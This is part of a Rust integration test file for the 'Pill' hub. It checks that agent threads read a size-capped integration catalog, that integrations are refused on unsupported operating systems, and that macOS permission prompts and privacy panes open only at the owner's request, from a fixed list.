    let said: Vec<&str> = shown.iter().map(|i| i["id"].as_str().unwrap()).collect();
    let total = listed["total"].as_u64().unwrap_or_else(|| panic!("{listed}")) as usize;
    assert_eq!((said.len(), total), (CATALOG_MOST, ids.len()), "cut at {CATALOG_MOST}, the total said whole: {said:?}");
    assert!(total > CATALOG_MOST);
    // Kept inline: the index alone, said to be cut and how to read on.
    let bytes = serde_json::to_vec(&listed).unwrap().len();
    assert!(bytes <= AGENT_READ_BYTE_CAP, "{bytes} B: {listed}");
    assert!(listed["truncated"] == true && ["`query`", "usable_only"].iter().all(|way| listed["note"].as_str().is_some_and(|note| note.contains(way))), "{listed}");
    assert!(shown.iter().all(|row| row.as_object().unwrap().keys().all(|key| ["id", "name", "connected", "usable", "state", "media_render"].contains(&key.as_str()))), "{listed}");
    // Words many match: held to the cap too, one at least in full.
    let many = w.answered("integration_catalog", json!({ "query": "cloud" })).await;
    let rows = many["integrations"].as_array().unwrap();
    assert!(serde_json::to_vec(&many).unwrap().len() <= AGENT_READ_BYTE_CAP && many["total"].as_u64().unwrap() > 3, "{many}");
    assert!(rows.iter().any(|row| row["recommend_when"].is_string()) && many["truncated"] == true && many["note"].is_string(), "{many}");
    assert_eq!(said[..3], ["github", "vercel", "docker"], "usable by id, then connected: {said:?}");
    for usable in &shown[..2] {
        assert!(usable["connected"] == json!(true) && usable["usable"].as_array().is_some_and(|u| !u.is_empty()), "{usable}");
    }
    assert_eq!((shown[2]["connected"].clone(), shown[2]["usable"].clone()), (json!(true), json!([])), "{}", shown[2]);
    // Then the unconnected, from the first by id.
    let rest: Vec<&str> = ids.iter().copied().filter(|id| !["docker", "github", "vercel"].contains(id)).take(CATALOG_MOST - 3).collect();
    assert_eq!(said[3..], rest[..], "{said:?}");
    for unconnected in &shown[3..] {
        assert!(unconnected["connected"] == json!(false) && unconnected["usable"] == json!([]), "{unconnected}");
    }

    let usable = w.answered("integration_catalog", json!({ "usable_only": true })).await;
    let said: Vec<&str> = usable["integrations"].as_array().unwrap_or_else(|| panic!("{usable}")).iter().map(|i| i["id"].as_str().unwrap()).collect();
    assert_eq!((said, usable["total"].as_u64()), (vec!["github", "vercel"], Some(2)), "{usable}");
    let _ = (&w.hub, &w.laptop_id);
}

/// Hill-Climb Wave 22A: `integration_catalog` with `setup` gives a thread
/// what its `query` matches, held to what a harness keeps inline, where it
/// was sent every manifest (600 KB) whatever it asked; a member's
/// `integration.catalog` is byte for byte what it was, whatever is asked
/// beside it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_thread_reads_the_setup_catalog_by_query_and_a_member_reads_it_whole() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let mut w = World::open_with("integrations-proxy-setup-query", &features, Runs::Laptop, |hub, plugins, _studio| {
        every_bundled(plugins);
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    w.connect("vercel", &studio, None, "standard");
    let bytes = |said: &Value| serde_json::to_vec(said).unwrap().len();
    let ids = |said: &Value| -> Vec<String> { said["entries"].as_array().unwrap_or_else(|| panic!("{said}")).iter().map(|e| e["id"].as_str().unwrap().to_owned()).collect() };

    // The golden: every manifest by id as Settings draws it, the plugins and
    // the machines, and no other key.
    let served = Catalog::load(&w._scratch.dir.join("plugins"));
    let entries: Vec<Value> = served.iter().filter(|e| !withheld_on_stable(&e.id)).map(|e| catalog_entry(&before_in_app_login(e))).collect();
    // An app that shows a member's own client the address it is sent says so;
    // one that says nothing is served the address each pins instead.
    let drawn = w.client.get("read", json!({ "name": "integration.catalog", "args": { "draws": ["connected_redirect"] } }));
    assert_eq!(drawn.to_string(), json!({ "entries": entries, "plugins": [], "node_capabilities": drawn["node_capabilities"] }).to_string());
    let older: Vec<Value> = served.iter().filter(|e| !withheld_on_stable(&e.id)).map(|e| catalog_entry(&before_connected_redirect(before_in_app_login(e)))).collect();
    let member = w.client.get("read", json!({ "name": "integration.catalog", "args": {} }));
    let golden = json!({ "entries": older, "plugins": [], "node_capabilities": member["node_capabilities"] });
    assert_eq!(member.to_string(), golden.to_string());
    let apart: Vec<&str> = entries.iter().zip(&older).filter(|(now, older)| now != older).filter_map(|(now, _)| now["id"].as_str()).collect();
    assert_eq!(apart, ["asana", "bamboohr", "box", "front", "hubspot", "pagerduty", "slack", "xero", "zoom"], "no other entry is touched");
    assert!(member["node_capabilities"][&studio]["profiles_v2"] == true && bytes(&member) > 100_000, "{} B", bytes(&member));
    for args in [json!({ "query": "github" }), json!({ "query": "no such thing" }), json!({ "setup": true, "query": "github", "usable_only": true })] {
        assert_eq!(w.client.get("read", json!({ "name": "integration.catalog", "args": args })).to_string(), golden.to_string(), "{args}: nothing of a thread's is a member's");
    }
    let manifest = |id: &str| entries.iter().find(|e| e["id"] == id).cloned().unwrap_or_else(|| panic!("{id}"));

    // No query (or a blank one): the index, connected first, under the cap.
    for args in [json!({ "setup": true }), json!({ "setup": true, "query": "" }), json!({ "setup": true, "query": "  \n" })] {
        let index = w.answered("integration_catalog", args.clone()).await;
        assert!(bytes(&index) <= AGENT_READ_BYTE_CAP, "{args}: {} B", bytes(&index));
        assert_eq!((&index["setup_omitted"], &index["truncated"], &index["total"]), (&json!(true), &json!(true), &json!(entries.len())), "{args}: {index}");
        assert!(index["note"].as_str().is_some_and(|note| note.contains("pass `query`")), "{index}");
        assert_eq!((index["entries"][0]["id"].as_str(), index["entries"][0]["connected"].as_bool()), (Some("vercel"), Some(true)), "{index}");
        assert!(ids(&index).len() > 20 && index["entries"].as_array().unwrap().iter().all(|e| e.get("auth").is_none() && e["name"].is_string() && e["connected"].is_boolean()), "{index}");
        assert_eq!(index["node_capabilities"][&studio], json!({ "os": member["node_capabilities"][&studio]["os"], "online": true }), "{index}");
    }

    // One named, over the cap by itself: whole, first, never cut inside; the
    // others its word matches a line each.
    let github = w.answered("integration_catalog", json!({ "setup": true, "query": " GitHub " })).await;
    assert!(bytes(&manifest("github")) > AGENT_READ_BYTE_CAP, "the premise");
    assert_eq!(github["entries"][0], manifest("github"));
    assert!(github["entries"].as_array().unwrap()[1..].iter().all(|e| e["setup_omitted"] == true && e.get("auth").is_none()), "{:?}", ids(&github));
    assert!(bytes(&github) < bytes(&manifest("github")) + 2 * AGENT_READ_BYTE_CAP, "{} B", bytes(&github));
    assert_eq!(github["node_capabilities"][&studio], member["node_capabilities"][&studio], "what each machine can do, in full");

    // Words many match: under the cap, one at least whole, the rest marked.
    let cloud = w.answered("integration_catalog", json!({ "setup": true, "query": "cloud" })).await;
    let shown = cloud["entries"].as_array().unwrap();
    let whole: Vec<&Value> = shown.iter().filter(|e| e.get("setup_omitted").is_none()).collect();
    assert!(!whole.is_empty() && whole.len() < shown.len() && cloud["total"].as_u64().unwrap() as usize >= shown.len(), "{cloud}");
    for one in whole {
        assert_eq!(*one, manifest(one["id"].as_str().unwrap()), "whole, never cut inside");
    }
    assert!(bytes(&cloud) <= AGENT_READ_BYTE_CAP && cloud["note"].as_str().is_some_and(|note| note.contains("`setup_omitted`")), "{} B: {cloud}", bytes(&cloud));

    // Nothing matches: empty, with a word on what to try, never an error.
    let none = w.answered("integration_catalog", json!({ "setup": true, "query": "zzyzx quux" })).await;
    assert_eq!((&none["entries"], &none["plugins"], &none["node_capabilities"], &none["total"]), (&json!([]), &json!([]), &json!({}), &json!(0)), "{none}");
    assert!(none["note"].as_str().is_some_and(|note| note.contains("No integration matches")) && none.get("truncated").is_none(), "{none}");

    // The machines alone, asked for so: as before.
    let machines = w.answered("integration_catalog", json!({ "setup": true, "only": "node_capabilities" })).await;
    assert_eq!(machines, json!({ "only": "node_capabilities", "node_capabilities": member["node_capabilities"] }));

    // One connected whose sign-in is not usable yet says so in either
    // index, never read as one that was not connected.
    w.client.done("integration.connect", json!({ "integration_id": "aws", "default_node": studio }));
    w.client.created("integration.profile_add", json!({ "integration_id": "aws", "name": "Work", "slug": "work", "fields": { "access_key_id": "AKIAEXAMPLE" } }));
    for (args, list) in [(json!({}), "integrations"), (json!({ "setup": true }), "entries")] {
        let index = w.answered("integration_catalog", args).await;
        let row = |id: &str| index[list].as_array().unwrap().iter().find(|i| i["id"] == id).cloned().unwrap_or_else(|| panic!("{id}: {index}"));
        assert_eq!((&row("aws")["connected"], &row("aws")["state"]), (&json!(false), &json!("not_checked")), "{index}");
        assert!(row("vercel").get("state").is_none() && bytes(&index) <= AGENT_READ_BYTE_CAP, "{index}");
    }
    let _ = (&w.hub, &w.laptop_id);
}

/// Wave 2A (Step 4, Review 1 P2-1 and Minor 1): a machine that says its
/// system is one an integration does not run on is refused it, in the
/// words a member reads, wherever it is named: Connect's default machine,
/// a connection's machine moved, a profile kept there, and an install,
/// which no order reaches. A machine that says nothing of its system is
/// never refused on a guess. The hub's gate reads the machine's own words,
/// so it holds the same on any host.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machine_of_a_system_an_integration_does_not_run_on_is_refused_it_wherever_it_is_named() {
    let scratch = Scratch::new("integrations-os-gate");
    let root = scratch.dir.join("plugins");
    for id in ["apple-notes", "shopify", "github"] {
        let to = root.join("integrations").join(id);
        std::fs::create_dir_all(&to).unwrap();
        std::fs::copy(shipped_manifest(id), to.join("pill-plugin.json")).unwrap();
    }
    let hub = HubProcess::start(&scratch.dir, &[("PILL_HUB_PLUGINS", root.to_str().unwrap()), ("PILL_HUB_CLIENTS", "127.0.0.1:0")]);
    let mut client = hub.client();
    let features: &[&str] = &[INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    let (linux_id, linux_key) = hub.pair("Box");
    let (mac_id, mac_key) = hub.pair("Studio");
    let (quiet_id, quiet_key) = hub.pair("Quiet");
    let hello = |id: String, key: String, os: Option<&'static str>| {
        let address = hub.address();
        async move {
            let greeted = match os {
                Some(os) => StandIn::hello_os(&address, &id, &key, features, os).await,
                None => StandIn::hello_full(&address, &id, &key, None, false, features).await,
            };
            match greeted {
                Greeted::Welcomed(stand, _) => stand,
                Greeted::Refused(why) => panic!("not welcomed: {why}"),
            }
        }
    };
    let mut linux = hello(linux_id.clone(), linux_key, Some("Ubuntu 24.04")).await;
    let mut mac = hello(mac_id.clone(), mac_key, Some("macOS 27")).await;
    let mut quiet = hello(quiet_id.clone(), quiet_key, None).await;
    // Each system said is on its machine's row.
    for (id, os) in [(&linux_id, "Ubuntu 24.04"), (&mac_id, "macOS 27")] {
        wait("the machine's system on its row", QUICK, || (client.get("row", json!({ "kind": "node", "id": id }))["row"]["os"] == os).then_some(()));
    }
    let invalid = |refused: Value| -> String {
        assert_eq!(refused["rejected"]["why"], "invalid", "{refused}");
        refused["rejected"]["reason"].as_str().unwrap_or_else(|| panic!("{refused}")).to_owned()
    };
    let notes_on_linux = "Apple Notes runs on Macs only: Box is a Linux machine";
    let shopify_on_mac = "Shopify runs on Linux only: Studio is a Mac";

    // Connect, its default machine of a system it does not run on.
    let refused = client.cmd("integration.connect", json!({ "integration_id": "apple-notes", "default_node": linux_id })).unwrap_err();
    assert_eq!(invalid(refused), notes_on_linux);
    let refused = client.cmd("integration.connect", json!({ "integration_id": "shopify", "default_node": mac_id })).unwrap_err();
    assert_eq!(invalid(refused), shopify_on_mac);
    assert!(client.get("rows", json!({ "kind": "integration_connection" })).as_array().unwrap().is_empty(), "nothing connected");

    // A machine that says nothing of its system: let through; and one of
    // its own system.
    let notes = client.created("integration.connect", json!({ "integration_id": "apple-notes", "default_node": quiet_id }));
    client.done("integration.connect", json!({ "integration_id": "shopify", "default_node": linux_id }));
    // Moved to one it does not run on: refused, kept where it was.
    let refused = client.cmd("integration.update", json!({ "connection": notes, "default_node": linux_id })).unwrap_err();
    assert_eq!(invalid(refused), notes_on_linux);
    assert_eq!(client.get("row", json!({ "kind": "integration_connection", "id": notes }))["row"]["default_node_id"], quiet_id.as_str());
    client.done("integration.update", json!({ "connection": notes, "default_node": mac_id }));
    // A profile kept there: added or moved, refused the same.
    let refused = client.cmd("integration.profile_add", json!({ "integration_id": "apple-notes", "name": "Box notes", "node": linux_id })).unwrap_err();
    assert_eq!(invalid(refused), notes_on_linux);
    let profile = client.created("integration.profile_add", json!({ "integration_id": "apple-notes", "name": "Studio notes", "node": mac_id }));
    let refused = client.cmd("integration.profile_update", json!({ "profile": profile, "node": linux_id })).unwrap_err();
    assert_eq!(invalid(refused), notes_on_linux);
    client.done("integration.profile_update", json!({ "profile": profile, "node": quiet_id }));

    // An install there: not done, in the same words, and the machine is
    // never sent an order.
    let said = client.done("integration.install", json!({ "integration_id": "apple-notes", "node_id": linux_id }));
    let out = &said["output"];
    assert_eq!((out["ok"].clone(), out["installed"].clone(), out["error"].clone()), (json!(false), json!(false), json!(notes_on_linux)), "{said}");
    assert!(tokio::time::timeout(Duration::from_millis(500), linux.until("an order it was never sent", order_of)).await.is_err(), "no install order reaches the machine");
    let said = client.done("integration.install", json!({ "integration_id": "shopify", "node_id": mac_id }));
    assert_eq!(said["output"]["error"], shopify_on_mac, "{said}");
    assert!(tokio::time::timeout(Duration::from_millis(500), mac.until("an order it was never sent", order_of)).await.is_err(), "no install order reaches the machine");

    // The machine that says nothing of its system is sent the order, with
    // the manifest's systems for it to hold itself to.
    let installing = {
        let mut client = hub.client();
        let quiet_id = quiet_id.clone();
        tokio::task::spawn_blocking(move || client.done("integration.install", json!({ "integration_id": "apple-notes", "node_id": quiet_id })))
    };
    let order = tokio::time::timeout(QUICK, quiet.until("the install order", order_of)).await.expect("the machine is asked");
    let IntegrationOp::Install { install } = &order.op else { panic!("{:?}", order.op) };
    assert_eq!(install.os_support, vec!["macos".to_owned()]);
    quiet.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id.clone(), result: IntegrationResult::Installed { installed: false, version: None, reason: Some("Runs on Macs only".into()) } })).await;
    let said = installing.await.unwrap();
    assert_eq!((said["output"]["installed"].clone(), said["output"]["error"].clone()), (json!(false), json!("Runs on Macs only")), "{said}");
}

/// Wave 4C: the owner's own check of a Mac's permission has macOS asked,
/// after a check that failed and only by a Mac that says it asks, and is run
/// again once it answered; one that passed, a look of the sheet's own and a
/// profile's test ask nothing. A pane of its settings is opened by the owner
/// alone, from a closed list and only one the integration asks for, on a Mac
/// alone, and a machine from before is told to update.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_macs_permission_is_asked_for_at_the_owners_press_and_its_settings_opened_there() {
    use pill_proto::integrations_exec::{LocalPermissionPane, INTEGRATION_LOCAL_PERMISSION_NATIVE_FEATURE, INTEGRATION_MCP_PROBE_FEATURE};
    let scratch = Scratch::new("integrations-local-permission");
    let root = scratch.dir.join("plugins");
    for id in ["apple-calendar", "apple-reminders", "imessage", "dia", "github"] {
        let to = root.join("integrations").join(id);
        std::fs::create_dir_all(&to).unwrap();
        std::fs::copy(shipped_manifest(id), to.join("pill-plugin.json")).unwrap();
    }
    let hub = HubProcess::start(&scratch.dir, &[("PILL_HUB_PLUGINS", root.to_str().unwrap()), ("PILL_HUB_CLIENTS", "127.0.0.1:0")]);
    let mut client = hub.client();
    const BEFORE: &[&str] = &[INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
    const NATIVE: &[&str] = &[INTEGRATION_EXEC_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_MCP_PROBE_FEATURE, INTEGRATION_LOCAL_PERMISSION_NATIVE_FEATURE];
    let (mac_id, mac_key) = hub.pair("Studio");
    let (old_id, old_key) = hub.pair("Attic");
    let (linux_id, linux_key) = hub.pair("Box");
    let hello = |id: String, key: String, features: &'static [&'static str], os: &'static str| {
        let address = hub.address();
        async move {
            match StandIn::hello_os(&address, &id, &key, features, os).await {
                Greeted::Welcomed(stand, _) => stand,
                Greeted::Refused(why) => panic!("not welcomed: {why}"),
            }
        }
    };
    let mut mac = hello(mac_id.clone(), mac_key, NATIVE, "macOS 27").await;
    let mut old = hello(old_id.clone(), old_key, BEFORE, "macOS 13").await;
    let mut linux = hello(linux_id.clone(), linux_key, NATIVE, "Ubuntu 24.04").await;
    for (id, os) in [(&mac_id, "macOS 27"), (&old_id, "macOS 13"), (&linux_id, "Ubuntu 24.04")] {
        wait("the machine's system on its row", QUICK, || (client.get("row", json!({ "kind": "node", "id": id }))["row"]["os"] == os).then_some(()));
    }
    let send = |name: &'static str, args: Value| {
        let mut client = hub.client();
        tokio::task::spawn_blocking(move || client.cmd(name, args))
    };
    async fn next(stand: &mut StandIn, result: IntegrationResult) -> IntegrationOp {
        let order = tokio::time::timeout(QUICK, stand.until("the machine's order", order_of)).await.expect("the machine is asked");
        stand.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id, result })).await;
        order.op
    }
    async fn quiet(stand: &mut StandIn, why: &str) {
        assert!(tokio::time::timeout(Duration::from_millis(400), stand.until("an order it was never sent", order_of)).await.is_err(), "{why}");
    }
    let refused = |reason: &str| IntegrationResult::Probed { found: true, ok: false, reason: Some(reason.into()) };
    let ok = || IntegrationResult::Probed { found: true, ok: true, reason: None };
    let not_asked = "Pill Node has not asked for access to your calendars yet";
    let asks = |integration: &str, node: &str, press: Option<bool>| {
        let mut args = json!({ "integration_id": integration, "step": "probe", "node_id": node });
        if let Some(press) = press {
            args["ask_permission"] = json!(press);
        }
        args
    };
    let probe = |node: &str| asks("apple-calendar", node, Some(true));
    let look = |node: &str| asks("apple-calendar", node, Some(false));
    let put = |asked: bool, reason: Option<&str>| IntegrationResult::LocalPermissionAsked { asked, reason: reason.map(str::to_owned) };

    // The owner's press: checked, asked, and checked again once allowed.
    let asked = send("integration.owner_step", probe(&mac_id));
    assert!(matches!(next(&mut mac, refused(not_asked)).await, IntegrationOp::Probe { .. }), "the check comes first");
    let ask = next(&mut mac, put(true, None)).await;
    assert_eq!(ask, IntegrationOp::LocalPermissionAsk { integration_id: "apple-calendar".into() });
    assert!(matches!(next(&mut mac, ok()).await, IntegrationOp::Probe { .. }), "and again");
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], true);
    // Turned down: macOS's answer, with no other check.
    let asked = send("integration.owner_step", probe(&mac_id));
    next(&mut mac, refused(not_asked)).await;
    next(&mut mac, put(true, Some("Pill Node needs full access to your calendars"))).await;
    let said = asked.await.unwrap().unwrap();
    assert_eq!((said["output"]["ok"].clone(), said["output"]["error"].clone()), (json!(false), json!("Pill Node needs full access to your calendars")));
    // A check that passed is the answer: nothing is asked over it, so no
    // question of another integration's can turn it into a failure.
    for (integration, press) in [("apple-calendar", Some(true)), ("apple-calendar", None), ("imessage", Some(true)), ("imessage", None)] {
        let asked = send("integration.owner_step", asks(integration, &mac_id, press));
        next(&mut mac, ok()).await;
        assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], true, "{integration} {press:?}");
        quiet(&mut mac, "a check that passed asks nothing").await;
    }
    // A screen from before says nothing of asking: macOS is asked where its
    // own check found it has not, as that check did itself before; and
    // never for Messages, whose check only reads a file.
    let asked = send("integration.owner_step", asks("apple-calendar", &mac_id, None));
    next(&mut mac, refused(not_asked)).await;
    assert_eq!(next(&mut mac, put(true, None)).await, IntegrationOp::LocalPermissionAsk { integration_id: "apple-calendar".into() });
    next(&mut mac, ok()).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], true);
    let closed = "Pill Node needs Full Disk Access to read your messages: open System Settings › Privacy & Security › Full Disk Access, turn on Pill Node, then check again";
    let asked = send("integration.owner_step", asks("imessage", &mac_id, None));
    next(&mut mac, refused(closed)).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["error"], closed);
    quiet(&mut mac, "a screen from before never starts Messages").await;
    // Where nothing was asked the check stands and is run once: Dia, which
    // has no question here, and Messages, whose own waits on nobody.
    for (integration, why) in [("dia", "Dia Browser is not running. Open Dia and retry."), ("imessage", closed)] {
        let asked = send("integration.owner_step", asks(integration, &mac_id, Some(true)));
        next(&mut mac, refused(why)).await;
        assert_eq!(next(&mut mac, put(false, None)).await, IntegrationOp::LocalPermissionAsk { integration_id: integration.into() });
        assert_eq!(asked.await.unwrap().unwrap()["output"]["error"], why, "{integration}");
        quiet(&mut mac, "not checked a second time").await;
    }
    // Not installed there: nothing to ask for.
    let asked = send("integration.owner_step", probe(&mac_id));
    next(&mut mac, IntegrationResult::Probed { found: false, ok: false, reason: None }).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], false);
    quiet(&mut mac, "a tool not there asks for nothing").await;
    // The sheet's own look, and another integration's check, ask nothing.
    let asked = send("integration.owner_step", look(&mac_id));
    next(&mut mac, refused(not_asked)).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["error"], not_asked);
    quiet(&mut mac, "a look asks nothing").await;
    let asked = send("integration.owner_step", json!({ "integration_id": "github", "step": "probe", "node_id": mac_id }));
    assert!(matches!(next(&mut mac, refused("not logged in")).await, IntegrationOp::Probe { .. }));
    assert_eq!(asked.await.unwrap().unwrap()["output"]["error"], "not logged in");
    quiet(&mut mac, "GitHub needs no permission of macOS's").await;
    // A Mac from before: its check stands, never an order it cannot read.
    let asked = send("integration.owner_step", probe(&old_id));
    next(&mut old, refused("Calendar access denied")).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["error"], "Calendar access denied");
    quiet(&mut old, "one from before is sent no ask").await;

    // A profile's test only checks.
    client.done("integration.connect", json!({ "integration_id": "apple-calendar", "default_node": mac_id }));
    client.created("integration.profile_add", json!({ "integration_id": "apple-calendar", "name": "Studio", "slug": "studio", "node": mac_id }));
    let asked = send("integration.profile_test", json!({ "integration_id": "apple-calendar", "profile_id": "studio" }));
    next(&mut mac, refused(not_asked)).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], false);
    quiet(&mut mac, "a test asks nothing").await;
    // Not asked yet is no permission taken back from a new profile; from one
    // that worked it is, and the owner is told; moved to another Mac it is
    // new there again.
    let stood = |client: &mut Client| {
        let rows = client.get("rows", json!({ "kind": "integration_profile" }));
        let row = &rows[0]["row"];
        (row["auth_state"].as_str().unwrap_or_default().to_owned(), row["health_incident_epoch"].as_u64().unwrap_or(0), row["id"].as_str().unwrap_or_default().to_owned())
    };
    let (state, incidents, studio) = stood(&mut client);
    assert_eq!((state.as_str(), incidents), ("unchecked", 0));
    for (answer, state, incidents) in [(ok(), "ok", 0), (refused(not_asked), "permission_revoked", 1), (refused(not_asked), "permission_revoked", 1), (ok(), "ok", 1)] {
        let asked = send("integration.profile_test", json!({ "integration_id": "apple-calendar", "profile_id": "studio" }));
        next(&mut mac, answer).await;
        asked.await.unwrap().unwrap();
        let now = stood(&mut client);
        assert_eq!((now.0.as_str(), now.1), (state, incidents));
    }
    client.done("integration.profile_update", json!({ "profile": studio, "node": old_id }));
    assert_eq!(stood(&mut client).0, "unchecked", "moved: not checked there");
    let asked = send("integration.profile_test", json!({ "integration_id": "apple-calendar", "profile_id": "studio" }));
    next(&mut old, refused(not_asked)).await;
    asked.await.unwrap().unwrap();
    let now = stood(&mut client);
    assert_eq!((now.0.as_str(), now.1), ("unchecked", 1), "no incident more, though it was good once");
    // Moved while a check of it runs: what the Mac it left says, good or
    // not, is not kept of the one it runs on now.
    let mut at = &mac_id;
    for answer in [ok(), refused(closed)] {
        let (stand, to) = if at == &mac_id { (&mut old, &mac_id) } else { (&mut mac, &old_id) };
        let asked = send("integration.profile_test", json!({ "integration_id": "apple-calendar", "profile_id": "studio" }));
        let order = tokio::time::timeout(QUICK, stand.until("the machine's order", order_of)).await.expect("the machine is asked");
        client.done("integration.profile_update", json!({ "profile": studio, "node": to }));
        stand.send(&NodeFrame::IntegrationAnswer(IntegrationAnswer { id: order.id, result: answer })).await;
        asked.await.unwrap().unwrap();
        let now = stood(&mut client);
        assert_eq!((now.0.as_str(), now.1), ("unchecked", 1), "moved meanwhile: not checked where it runs now");
        at = &old_id;
    }

    // The pane, opened there; and why not, as the Mac says it. The machine is
    // named as `node_id` or `node`.
    let pane = |integration: &str, node: &str, pane: &str| json!({ "integration_id": integration, "node_id": node, "pane": pane });
    let asked = send("integration.open_privacy_pane", pane("imessage", &mac_id, "full_disk_access"));
    let op = next(&mut mac, IntegrationResult::PrivacyPaneOpened { ok: true, reason: None }).await;
    assert_eq!(op, IntegrationOp::OpenPrivacyPane { pane: LocalPermissionPane::FullDiskAccess });
    assert_eq!(asked.await.unwrap().unwrap()["output"], json!({ "kind": "integration_owner_step", "ok": true }));
    let asked = send("integration.open_privacy_pane", json!({ "integration_id": "apple-calendar", "node": mac_id, "pane": "calendars" }));
    next(&mut mac, IntegrationResult::PrivacyPaneOpened { ok: false, reason: Some("nobody is signed in at this Mac's screen".into()) }).await;
    assert_eq!(asked.await.unwrap().unwrap()["output"]["error"], "nobody is signed in at this Mac's screen");
    let asked = send("integration.open_privacy_pane", pane("apple-reminders", &mac_id, "reminders"));
    assert_eq!(next(&mut mac, IntegrationResult::PrivacyPaneOpened { ok: true, reason: None }).await, IntegrationOp::OpenPrivacyPane { pane: LocalPermissionPane::Reminders });
    assert_eq!(asked.await.unwrap().unwrap()["output"]["ok"], true);
    // Never an address, a pane off the list, one the integration does not
    // ask for, or a machine or an integration not known.
    for args in [
        pane("apple-calendar", &mac_id, "x-apple.systempreferences:com.apple.preference.security?Privacy_Camera"),
        pane("apple-calendar", &mac_id, "unknown"),
        json!({ "integration_id": "apple-calendar", "node_id": mac_id, "pane": 3 }),
        json!({ "integration_id": "apple-calendar", "node_id": mac_id }),
        pane("github", &mac_id, "full_disk_access"),
        pane("apple-calendar", &mac_id, "full_disk_access"),
        pane("apple-reminders", &mac_id, "automation"),
        pane("nothing-here", &mac_id, "calendars"),
        json!({ "node_id": mac_id, "pane": "calendars" }),
        pane("apple-calendar", "Studio", "calendars"),
        pane("apple-calendar", "nod_01ARZ3NDEKTSV4RRFFQ69G5F01", "calendars"),
    ] {
        let why = send("integration.open_privacy_pane", args.clone()).await.unwrap().unwrap_err();
        assert_eq!(why["rejected"]["why"], "invalid", "{args}: {why}");
    }
    quiet(&mut mac, "none of them reached it").await;
    // A machine that is no Mac, and a Mac from before.
    let said = send("integration.open_privacy_pane", pane("apple-calendar", &linux_id, "calendars")).await.unwrap().unwrap();
    assert_eq!(said["output"]["error"], "Only a Mac has System Settings to open: Box is not one", "{said}");
    quiet(&mut linux, "never asked").await;
    let said = send("integration.open_privacy_pane", pane("apple-calendar", &old_id, "calendars")).await.unwrap().unwrap();
    assert_eq!((said["output"]["ok"].clone(), said["output"]["error"].clone()), (json!(false), json!("Update Pill on Attic to open its settings from here")), "{said}");
    quiet(&mut old, "one from before is never sent the order").await;
}

/// Wave 4C: a thread's `integration_owner_step` opens only a pane the
/// integration it names asks for, never another's by way of one it may set
/// up; and its check never has macOS ask, whatever it says.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_setup_step_opens_only_its_integrations_own_pane_and_asks_nothing() {
    use pill_proto::integrations_exec::{LocalPermissionPane, INTEGRATION_LOCAL_PERMISSION_NATIVE_FEATURE};
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE, INTEGRATION_LOCAL_PERMISSION_NATIVE_FEATURE];
    let mut w = World::open_with("integrations-proxy-thread-pane", &features, Runs::Laptop, |hub, plugins, _| {
        let to = plugins.join("integrations").join("apple-calendar");
        std::fs::create_dir_all(&to).unwrap();
        std::fs::copy(self::plugins().join("integrations/apple-calendar/pill-plugin.json"), to.join("pill-plugin.json")).unwrap();
        hub.stop();
        hub.start_again();
    })
    .await;
    let studio = w.studio_id.clone();
    for (integration, pane) in [("github", "full_disk_access"), ("github", "automation"), ("apple-calendar", "full_disk_access")] {
        let why = w.refused("integration_owner_step", json!({ "integration_id": integration, "node_id": studio, "step": "open_privacy_pane", "pane": pane })).await;
        assert!(why.contains("asks for no such permission"), "{integration} {pane}: {why}");
    }
    for named in ["node_id", "node"] {
        let mut args = json!({ "integration_id": "apple-calendar", "step": "open_privacy_pane", "pane": "calendars" });
        args[named] = json!(studio);
        let call = w.call("integration_owner_step", args).await;
        let order = w.studio_answers(IntegrationResult::PrivacyPaneOpened { ok: true, reason: None }).await;
        assert_eq!(order.op, IntegrationOp::OpenPrivacyPane { pane: LocalPermissionPane::Calendars }, "{named}");
        assert_eq!(w.result(&call).await.error, None, "{named}");
    }
    let call = w.call("integration_owner_step", json!({ "integration_id": "apple-calendar", "node_id": studio, "step": "probe", "ask_permission": true })).await;
    w.studio_answers(IntegrationResult::Probed { found: true, ok: false, reason: Some("Pill Node has not asked for access to your calendars yet".into()) }).await;
    let said = w.result(&call).await;
    assert!(format!("{:?} {}", said.error, said.content).contains("has not asked for"), "{said:?}");
    assert!(tokio::time::timeout(Duration::from_millis(400), w.studio.until("an ask it was never sent", order_of)).await.is_err(), "a thread's check asks nothing");
}

/// Wave 2A (Review 2): a thread's move of a connection's default machine is
/// held to the systems the integration runs on, as the member's own is: a
/// Mac-only one moved onto a Linux machine is refused at the thread's call
/// in the same words, never asked of the member, and the connection stays
/// where it was. A machine that says nothing of its system is still asked.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_threads_move_of_a_mac_only_integration_onto_a_linux_machine_is_refused() {
    let features = [INTEGRATION_EXEC_FEATURE, INTEGRATION_SANDBOX_FEATURE, INTEGRATION_EGRESS_CONFINEMENT_FEATURE, INTEGRATION_PROFILES_V2_FEATURE];
